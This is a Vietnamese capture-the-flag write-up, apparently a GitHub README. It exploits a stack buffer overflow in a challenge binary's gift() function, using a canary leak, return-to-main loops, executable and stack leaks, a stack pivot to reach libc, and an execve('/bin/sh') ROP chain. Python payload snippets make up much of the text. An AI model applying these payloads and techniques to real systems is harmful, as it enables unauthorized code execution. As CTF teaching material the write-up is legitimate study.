### 1 FIND BUG
____________________________________________________________________________________________________________________________________________________________________________
- Chúng ta có hàm main:

<img width="569" height="121" alt="image" src="https://github.com/user-attachments/assets/e41c3c5d-9e0c-4c4d-b429-32a83a5393e5" />

- Va hàm gift:

<img width="437" height="384" alt="image" src="https://github.com/user-attachments/assets/56dcd36d-4b0b-42d4-b8e9-02d6907eb8d4" />


---> bug buffer overflow 
- Ở đây bên trong hàm gift có một biến v1=0, vòng lặp sẽ kiểm tra v1 <= 1 ---> nghĩa là có thể nhập payload 2 lần:
  + Lần 1 là có thể ghi đè thoải mái khi v1 nằm ở [rbp - 0x28] == 0 nên ta có thể tận dụng lân này để đi leak các đia chỉ 
  + Lần 2 khi v1 =1 thì sẽ thoát khỏi vòng lặp và quay lại main đồng thời kiểm tra canary --> loop về main 

- Checksec ta thấy :

<img width="811" height="204" alt="image" src="https://github.com/user-attachments/assets/d5f272ad-784d-4318-aac0-41597acf2f5c" />

### 2 IDEA
____________________________________________________________________________________________________________________________________________________________________________

- Hướng đi của ta sẽ là leak được libc để thực thi system("/bin/sh")
- Nhưng khi nhìn lại bên trong stack thi bên trong phạm vi có thể leak không hề có một địa chỉ libc nào

   <img width="489" height="357" alt="image" src="https://github.com/user-attachments/assets/b245f0e9-4e54-4f0c-8c58-644fcd389ee5" />

- Vậy nên ta sẽ phải stack pivot cho nó đến gần với vùng stack có địa chị libc để trong vòng 0x40 có thể leak được libc
- Đầu tiên mình sẽ leak Canary


Bước 1 :
- Leak canary :

```python
payload = b'A'*25
sa(b'> ',payload)
p.recvuntil(b'A'*25)
canary_leak = u64(b'\x00'+p.recv(7))
info(b'CANARY LEAK :'+ hex(canary_leak).encode())
```
<img width="837" height="208" alt="image" src="https://github.com/user-attachments/assets/4b3d2f6d-4d5a-498d-b893-f5f6e3221934" />

- Ghi đè 1 byte của địa chỉ rip đang trỏ đến là địa chỉ ngay sau hàm gift, Thay đổi địa chỉ trỏ đến sau hàm gift thành địa chỉ main

```python
payload = b'A'*24
payload += p64(canary_leak)
payload += b'B'*8
payload += b'\xa2'  
sa(b'> ',payload)
```

<img width="717" height="154" alt="image" src="https://github.com/user-attachments/assets/665965bd-299f-4abe-bdcd-0aaf8d38f66c" />

chương trình sẽ tiếp tục chạy lại về main

Bước 2 :
- Ở ta cần leak thêm exe để chút nữa ta loop lại về hàm read của gift ở bên trong dễ hơn 
- Nhập payload để Leak exe :

```python
payload = b'A'*0x28
sa(b'> ',payload)
```
<img width="713" height="144" alt="image" src="https://github.com/user-attachments/assets/e8cfbbe6-b760-4da2-9e74-64dd325bcefb" />
<img width="803" height="194" alt="image" src="https://github.com/user-attachments/assets/ee07d8df-776f-45be-b11f-605b153544c4" />

- Loop về main để chuẩn bị leak stack:
```python
payload = b'A'*0x18
payload += p64(canary_leak)
payload += b'A'*8
payload += p64(exe_main)
sa(b'> ',payload)
```

Bước 3 :
- Tiếp theo ta Leak nốt stack để stack pivot :
```python
payload = b'A'*0x40
sa(b'> ',payload)
```
  <img width="959" height="521" alt="image" src="https://github.com/user-attachments/assets/2a77a87d-4bcc-42c0-ad32-a4ba72f06779" />
  <img width="811" height="163" alt="image" src="https://github.com/user-attachments/assets/d8eb2ac3-0963-4064-8733-9c8c6062c130" />

- Chương trình chay đến leave,ret , ta Stack pivot về một vùng địa chỉ gần với nơi có đia chỉ libc trong khu vực 0x40 byte được ghi

<img width="867" height="332" alt="image" src="https://github.com/user-attachments/assets/a0faeb67-b955-4103-ada0-a719104182eb" />


Đồng thời ghi đè để loop về hàm main 
```python
payload = b'A'*24
payload += p64(canary_leak)
payload += p64(fake_rbp)
payload += p64(exe_main -2)
payload += p64(fake_rbp)
payload += p64(exe_main)
sa(b'> ',payload)
```
  
Bước 4 :
- Sau khi stack pivot xong , chương trình sẽ loop lại về hàm gift, và  ta đã có thể leak được libc :
```python
payload = b'A'*40
sa(b'> ',payload)
```
  <img width="1110" height="300" alt="image" src="https://github.com/user-attachments/assets/042b3587-c4d7-491b-a574-e30b79d637d8" />
  <img width="809" height="200" alt="image" src="https://github.com/user-attachments/assets/c9c9348c-39c9-4a7f-862d-d46042f37ddf" />

-  Nhập lần 2 ghi đè rip thành gadget pop rax để gán rax bằng 1 đia chỉ rw section
```python
payload = b'A'*0x18
payload += p64(canary_leak)
payload += p64(fake_rbp_2)
payload += p64(pop_rax)
payload += p64(fake_rbp_2) 
payload += p64(exe_main-0x71)
sa(b'> ',payload)
```
-  Loop về read,tại đây rsi = rax = rw_section ---> ghi dữ liêu vào trong rw section 

  <img width="482" height="137" alt="image" src="https://github.com/user-attachments/assets/c6aed2a7-8ade-4093-a426-2404a51525ed" />

  <img width="782" height="218" alt="image" src="https://github.com/user-attachments/assets/703f15d0-c4c2-4b76-a2b4-27cdddd6d780" />

- Nhập  các ROPgadget cần thiết vào trong rw section
- Do sau khi leave,ret rbp thay đổi thành rw section mà rsi đang trỏ đến, thì khi xem lại ta thấy được vị trí rbp-0x28 mới đã bằng 0 nên ta có thể nhập 2 lần ,lần lượt ở rbp và vị trí rbp -0x20 (QUÁ NGON!!!)

payload tại rbp:
```python
payload = p64(fake_rbp_2)
payload += p64(pop_rdi)
payload += p64(fake_rbp_2-0x10)
payload += p64(pop_rsi)
payload +=p64(0)
payload += p64(pop_rax)
payload += p64(0x3b)
payload += p64(syscall)
```
payload ghi vào rbp -0x20
```python
payload =b'A'*0x10
payload += b'/bin/sh\x00'
payload +=p64(canary_leak)
```
- Lần lượt pop rsi(cho bằng 0), pop rdi(cho bằng địa chỉ chứa /bin/sh), pop rax(cho bằng 0x3b)

  <img width="852" height="371" alt="image" src="https://github.com/user-attachments/assets/a99bca7a-bd94-4246-8d92-d83dfc38ccf8" />

- Chay tiếp và ta sẽ thực thi được /bin/sh

-__- YAYYYYYYYYYY ta đã có shell (trái tim cô ấy :(( )
  <img width="809" height="371" alt="image" src="https://github.com/user-attachments/assets/271858ed-9816-465d-976e-662e9bf0253e" />
